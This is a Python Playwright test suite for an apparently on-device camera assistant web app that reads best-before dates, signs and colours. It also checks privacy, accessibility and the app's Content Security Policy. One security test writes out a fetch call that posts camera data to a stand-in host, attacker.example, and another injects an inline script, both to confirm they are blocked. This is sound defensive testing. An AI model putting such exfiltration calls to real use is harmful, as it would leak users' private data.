"""
End-to-end browser tests for the Visual Assistant.

Runs the real app in Chrome with a fake camera that shows images from the
test set, then checks answers, privacy, security and accessibility.
Used by GitHub Actions on every push (see .github/workflows/ci.yml).

  python3 tests/browser/e2e.py            (needs a local server on :8765)

Environment: CHROME=/path/to/chrome to use a system Chrome instead of
Playwright's bundled Chromium.
"""
import json
import os
import subprocess
import sys
import time

from playwright.sync_api import sync_playwright

ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), '..', '..'))
BASE = os.environ.get('BASE_URL', 'http://localhost:8765/')
CAM = os.path.join(ROOT, 'tests', 'browser', 'cam')
AXE = os.path.join(ROOT, 'tests', 'browser', 'axe.min.js')
results = []


def check(name, ok, detail=''):
    results.append({'test': name, 'passed': bool(ok), 'detail': detail})
    print(('PASS ' if ok else 'FAIL ') + name + (f'  ({detail})' if detail else ''))


def image_path(image):
    folder = 'testset-real' if image.startswith('real-') else 'testset-dot' if image.startswith('dot-') else 'testset'
    return os.path.join(ROOT, 'harness', folder, image + '.jpg')


def make_feed(image):
    """Turn a test-set image into a 4-second fake camera video (.y4m) at its own size."""
    os.makedirs(CAM, exist_ok=True)
    out = os.path.join(CAM, image + '.y4m')
    if not os.path.exists(out):
        subprocess.run(['ffmpeg', '-v', 'error', '-y', '-loop', '1', '-i', image_path(image), '-t', '4', '-r', '10',
                        '-vf', 'scale=trunc(iw/2)*2:trunc(ih/2)*2', '-pix_fmt', 'yuv420p', out], check=True)
    return out


def launch(p, feed):
    args = ['--no-sandbox', '--use-fake-ui-for-media-stream', '--use-fake-device-for-media-stream',
            '--use-file-for-fake-video-capture=' + make_feed(feed)]
    kw = {'args': args}
    if os.environ.get('CHROME'):
        kw['executable_path'] = os.environ['CHROME']
    return p.chromium.launch(**kw)


# Every message shown while working, to catch contradictory guidance.
WATCH = """(() => { window.__said = []; new MutationObserver(() => {
  const t = document.getElementById('cardText').textContent; if (t) window.__said.push(t); })
  .observe(document.getElementById('cardText'), { childList: true, characterData: true, subtree: true }); })()"""


def ask_and_wait(feed, question, expect_kind='answer', bypass_csp=False, photo=None):
    """Start the app on a fake camera (or a photo), ask via a quick-question
    button, return (answer text, seconds, external hosts contacted, messages shown)."""
    with sync_playwright() as p:
        b = launch(p, feed)
        ctx = b.new_context(viewport={'width': 412, 'height': 915}, permissions=['camera'], bypass_csp=bypass_csp)
        pg = ctx.new_page()
        hosts = set()
        pg.on('request', lambda r: hosts.add(r.url.split('/')[2]) if not r.url.startswith(BASE) else None)
        pg.goto(BASE)
        pg.get_by_role('button', name='Start').click()
        pg.wait_for_timeout(1500)
        if photo:
            pg.get_by_role('button', name='Settings').click()
            pg.set_input_files('#photoInput', image_path(photo))
            pg.wait_for_timeout(800)
        pg.evaluate(WATCH)
        hosts.clear()  # only count requests made while answering
        t = time.time()
        pg.get_by_role('button', name=question).click()
        pg.locator(f'#card[data-kind="{expect_kind}"]').wait_for(timeout=60000)
        text = pg.inner_text('#cardText')
        secs = round(time.time() - t, 1)
        said = pg.evaluate('window.__said')
        last_read.clear()
        last_read.update(pg.evaluate(READ_OUT))
        b.close()
        return text, secs, sorted(hosts), said


# The "Read: ..." line under the camera view.
READ_OUT = '''(() => { const e = document.getElementById('readOut');
  return { shown: !e.hidden, text: e.textContent, hidden_from_sr: e.getAttribute('aria-hidden') === 'true' }; })()'''
last_read = {}


def main():
    # 1. Answers (the core of the proof of concept)
    text, secs, hosts, errors = ask_and_wait('date-00-clear-0', 'Best-before date')
    check('reads a use-by date from the camera', text == 'The use by date appears to read 18 September 2026.',
          f'{secs}s: {text}')
    check('answers within 5 seconds', secs < 5, f'{secs}s')
    # 2. Privacy: nothing leaves the device while answering
    check('no network requests while reading the camera', not hosts, f'hosts: {hosts or "none"}')

    # Phone testing found these failed: small print in a cluttered scene, from
    # the live camera (1080x1920) and from an uploaded 12-megapixel photo.
    text, secs, _, said = ask_and_wait('real-date-02-camera-mid', 'Best-before date')
    check('reads small print among other packs (live camera)',
          text == 'The best before date appears to read 3 January 2027.', f'{secs}s: {text}')
    contradiction = [m for m in said if 'closer' in m and 'back' in m]
    check('never says "move closer" and "move back" at once', not contradiction, str(contradiction[:1]))

    text, secs, _, _ = ask_and_wait('date-00-clear-0', 'Best-before date', photo='real-date-06-photo-mid')
    check('reads the date from an uploaded 12 MP photo', text == 'The use by date appears to read 10 January 2027.',
          f'{secs}s: {text}')

    # Dot-matrix (inkjet) date with its label printed separately: read under the label.
    text, secs, _, _ = ask_and_wait('dot-date-00-camera-close', 'Best-before date')
    check('reads a dot-matrix best-before date', text == 'The best before date appears to read 12 June 2027.',
          f'{secs}s: {text}')
    check('shows what it read under the camera (not read out to screen readers)',
          last_read.get('shown') and last_read.get('text', '').startswith('Read: ') and last_read.get('hidden_from_sr'),
          last_read.get('text', '')[:80])
    # Only a display-until date: never given as the date; the user is told why.
    text, secs, _, said = ask_and_wait('dot-date-09-camera-close', 'Best-before date')
    check('a display-until date is never given as the best-before date', 'February' not in text, f'{secs}s: {text[:90]}')
    told = [m for m in said + [text] if 'display-until date, but no use-by or best-before' in m]
    check('says it can only see a display-until date', bool(told),
          'said: ' + ' / '.join(dict.fromkeys(m[:60] for m in said))[:300])

    text, secs, _, _ = ask_and_wait('sign-03-clear-0', 'Read a sign')
    check('reads a sign', text == 'The sign appears to say: TOILETS', f'{secs}s: {text}')

    text, secs, _, _ = ask_and_wait('colour-01-clear-0', 'What colour?')
    check('names a colour', 'navy blue' in text, f'{secs}s: {text}')

    text, secs, _, _ = ask_and_wait('date-00-blur-1', 'Best-before date')
    check('a blurred label is read correctly or declined, never misread',
          text == 'The use by date appears to read 18 September 2026.' or "won't guess" in text, f'{secs}s: {text}')

    text, secs, _, _ = ask_and_wait('date-00-dark-2', 'Best-before date')
    check('declines an unreadable (very dark) label instead of guessing', "won't guess" in text or 'dark' in text, f'{secs}s: {text}')

    # Close camera returns to the start screen and releases the camera.
    with sync_playwright() as p:
        b = launch(p, 'date-00-clear-0')
        pg = b.new_context(viewport={'width': 412, 'height': 915}, permissions=['camera']).new_page()
        pg.goto(BASE); pg.get_by_role('button', name='Start').click(); pg.wait_for_timeout(1200)
        live_before = pg.evaluate("!!document.getElementById('video').srcObject")
        pg.get_by_role('button', name='Close camera').click(); pg.wait_for_timeout(300)
        home = pg.is_visible('#intro') and not pg.is_visible('#app')
        released = pg.evaluate("document.getElementById('video').srcObject === null")
        check('Close camera stops the camera and returns to the start screen', live_before and home and released)
        pg.get_by_role('button', name='Start').click(); pg.wait_for_timeout(1200)
        check('the camera can be started again after closing', pg.evaluate("!!document.getElementById('video').srcObject"))
        b.close()

    # Settings fit a small phone screen: Done is visible and works.
    with sync_playwright() as p:
        b = launch(p, 'date-00-clear-0')
        pg = b.new_context(viewport={'width': 360, 'height': 640}, permissions=['camera']).new_page()
        pg.goto(BASE); pg.get_by_role('button', name='Start').click(); pg.wait_for_timeout(800)
        pg.get_by_role('button', name='Settings').click(); pg.wait_for_timeout(300)
        done = pg.locator('#settings .dialog-head button')
        box = done.bounding_box()
        visible = box and box['y'] >= 0 and box['y'] + box['height'] <= 640
        done.click(); pg.wait_for_timeout(200)
        closed = not pg.evaluate("document.getElementById('settings').open")
        check('Settings fits a small phone screen and Done closes it', visible and closed, f'Done at y={box and round(box["y"])}')
        b.close()

    # Honest limits: unsupported requests get a clear answer, not a search.
    with sync_playwright() as p:
        b = launch(p, 'date-00-clear-0')
        pg = b.new_context(viewport={'width': 412, 'height': 915}, permissions=['camera']).new_page()
        pg.goto(BASE); pg.get_by_role('button', name='Start').click(); pg.wait_for_timeout(1000)
        pg.fill('#typed', 'Where are my keys?'); pg.press('#typed', 'Enter')
        pg.locator('#card[data-kind="answer"]').wait_for(timeout=10000)
        text = pg.inner_text('#cardText')
        check('says honestly what it cannot find', text.startswith("I can't look for keys"), text[:80])
        b.close()

    # 3. Security: the Content Security Policy blocks sending data elsewhere
    with sync_playwright() as p:
        b = launch(p, 'date-00-clear-0')
        pg = b.new_page()
        violations = []
        pg.on('console', lambda m: violations.append(m.text) if 'Content Security Policy' in m.text else None)
        pg.goto(BASE)
        outcome = pg.evaluate("""fetch('https://attacker.example/upload', {method: 'POST', body: 'camera-frame'})
            .then(() => 'sent').catch((e) => 'blocked: ' + e.message)""")
        check('security policy blocks uploading to another site', outcome.startswith('blocked'), outcome)
        check('the browser reports the policy violation', any('connect-src' in v for v in violations),
              (violations[0][:120] if violations else 'no report'))
        tf_ok = pg.evaluate("""tf.ready().then(async () => {
            const y = tf.conv2d(tf.randomNormal([1, 32, 32, 3]), tf.randomNormal([3, 3, 3, 4]), 1, 'same');
            return (await y.data()).length === 4096; }).catch(() => false)""")
        check('object detection engine (TensorFlow.js) runs under the strict policy', tf_ok)
        injected = pg.evaluate("""(() => { const s = document.createElement('script');
            s.textContent = 'window.__pwned = true'; document.body.appendChild(s); return window.__pwned === true; })()""")
        check('security policy blocks injected inline scripts', not injected)
        b.close()

    # 4. Accessibility: automated WCAG checks with axe-core
    with sync_playwright() as p:
        b = launch(p, 'date-00-clear-0')
        pg = b.new_context(viewport={'width': 412, 'height': 915}, bypass_csp=True, permissions=['camera']).new_page()

        def audit(name):
            pg.add_script_tag(path=AXE)
            r = pg.evaluate("axe.run(document, {runOnly: {type: 'tag', values: "
                            "['wcag2a','wcag2aa','wcag21a','wcag21aa','wcag22aa','best-practice']}})")
            v = [f"{x['id']} ({len(x['nodes'])})" for x in r['violations']]
            check(f'axe accessibility audit: {name}', not v, f"{len(r['passes'])} rules passed" + (f'; violations: {v}' if v else ''))

        pg.goto(BASE); pg.wait_for_timeout(500); audit('start screen')
        pg.get_by_role('button', name='Start').click(); pg.wait_for_timeout(1200)
        pg.get_by_role('button', name='Best-before date').click()
        pg.locator('#card[data-kind="answer"]').wait_for(timeout=45000); audit('assistant screen')
        pg.get_by_role('button', name='Settings').click(); pg.wait_for_timeout(300); audit('settings')
        b.close()

    os.makedirs(os.path.join(ROOT, 'docs', 'evidence'), exist_ok=True)
    with open(os.path.join(ROOT, 'docs', 'evidence', 'e2e-results.json'), 'w') as fh:
        json.dump({'when': time.strftime('%Y-%m-%d %H:%M'), 'results': results}, fh, indent=1)
    failed = [r for r in results if not r['passed']]
    print(f'\n{len(results) - len(failed)} of {len(results)} browser checks passed')
    sys.exit(1 if failed else 0)


if __name__ == '__main__':
    main()
